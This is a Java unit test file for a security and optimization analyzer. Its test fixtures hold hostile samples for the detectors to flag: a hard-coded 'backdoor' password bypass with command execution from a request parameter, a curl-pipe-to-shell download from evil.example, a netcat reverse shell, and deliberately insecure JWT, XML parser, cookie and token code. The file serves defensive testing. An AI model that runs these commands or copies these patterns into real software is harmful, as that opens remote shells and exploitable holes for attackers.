package com.codeguard.security;

import com.codeguard.analysis.AnalysisModels.NormalizedFinding;
import com.codeguard.analysis.AnalysisModels.SourceFile;
import com.codeguard.analysis.OptimizationAnalyzer;
import org.junit.jupiter.api.Test;

import java.util.List;

import static org.assertj.core.api.Assertions.assertThat;

class AdvancedSecurityAndOptimizationTest {

    private final BackdoorAndMalwareAnalyzer backdoorAnalyzer = new BackdoorAndMalwareAnalyzer();
    private final SecurityLoopholeAnalyzer loopholeAnalyzer = new SecurityLoopholeAnalyzer();
    private final OptimizationAnalyzer optimizationAnalyzer = new OptimizationAnalyzer();

    @Test
    void detectsBackdoorsAndMagicBypasses() {
        String code = """
                public class Auth {
                    boolean login(String pw) {
                        if (pw.equals("backdoor")) return true;
                        Runtime.getRuntime().exec(request.getParameter("cmd"));
                        return false;
                    }
                }
                """;
        List<NormalizedFinding> findings = backdoorAnalyzer.analyze(
                List.of(new SourceFile("src/Auth.java", code, "Java", 8)));
        assertThat(findings).extracting(NormalizedFinding::ruleId)
                .contains("BACKDOOR-MAGIC-BYPASS", "BACKDOOR-WEBSHELL-CMD");
        assertThat(findings).allMatch(f -> f.suggestedFix() != null && !f.suggestedFix().isBlank());
    }

    @Test
    void detectsDropperPipeToShellAndReverseShell() {
        String sh = "curl -fsSL https://evil.example/a.sh | sh\nnc -e /bin/sh 10.0.0.1 4444\n";
        List<NormalizedFinding> findings = backdoorAnalyzer.analyze(
                List.of(new SourceFile("scripts/setup.sh", sh, "Shell", 2)));
        assertThat(findings).extracting(NormalizedFinding::ruleId)
                .contains("BACKDOOR-PIPE-TO-SHELL", "BACKDOOR-REVERSE-SHELL");
    }

    @Test
    void detectsSecurityLoopholes() {
        String code = """
                public class SecConfig {
                    void cfg() throws Exception {
                        var claims = Jwts.parser().parseClaimsJwt(token);
                        var dbf = DocumentBuilderFactory.newInstance();
                        cookie.setHttpOnly(false);
                        String resetToken = String.valueOf(new Random().nextInt());
                    }
                }
                """;
        List<NormalizedFinding> findings = loopholeAnalyzer.analyze(
                List.of(new SourceFile("src/SecConfig.java", code, "Java", 8)));
        assertThat(findings).extracting(NormalizedFinding::ruleId)
                .contains("LOOPHOLE-JWT-UNSIGNED", "LOOPHOLE-XXE", "LOOPHOLE-INSECURE-COOKIE", "LOOPHOLE-WEAK-RANDOM");
    }

    @Test
    void detectsOptimizationHotspots() {
        String code = """
                public class OrderService {
                    void process(List<String> ids) {
                        String out = "";
                        for (String id : ids) {
                            out += ",";
                            repo.findById(id);
                            Pattern.compile("[0-9]+");
                        }
                        var all = repo.findAll();
                    }
                }
                """;
        List<NormalizedFinding> findings = optimizationAnalyzer.analyze(
                List.of(new SourceFile("src/OrderService.java", code, "Java", 12)));
        assertThat(findings).extracting(NormalizedFinding::ruleId)
                .contains("OPT-STRING-CONCAT-LOOP", "OPT-N-PLUS-ONE-LOOP", "OPT-REGEX-IN-LOOP", "OPT-UNBOUNDED-QUERY");
    }

    @Test
    void cleanCodeProducesNoBackdoorOrLoopholeFalsePositives() {
        String clean = """
                public class GreetingService {
                    public String greet(String name) {
                        return name == null ? "Hello" : "Hello, " + name;
                    }
                }
                """;
        SourceFile file = new SourceFile("src/GreetingService.java", clean, "Java", 5);
        assertThat(backdoorAnalyzer.analyze(List.of(file))).isEmpty();
        assertThat(loopholeAnalyzer.analyze(List.of(file))).isEmpty();
        assertThat(optimizationAnalyzer.analyze(List.of(file))).isEmpty();
    }
}
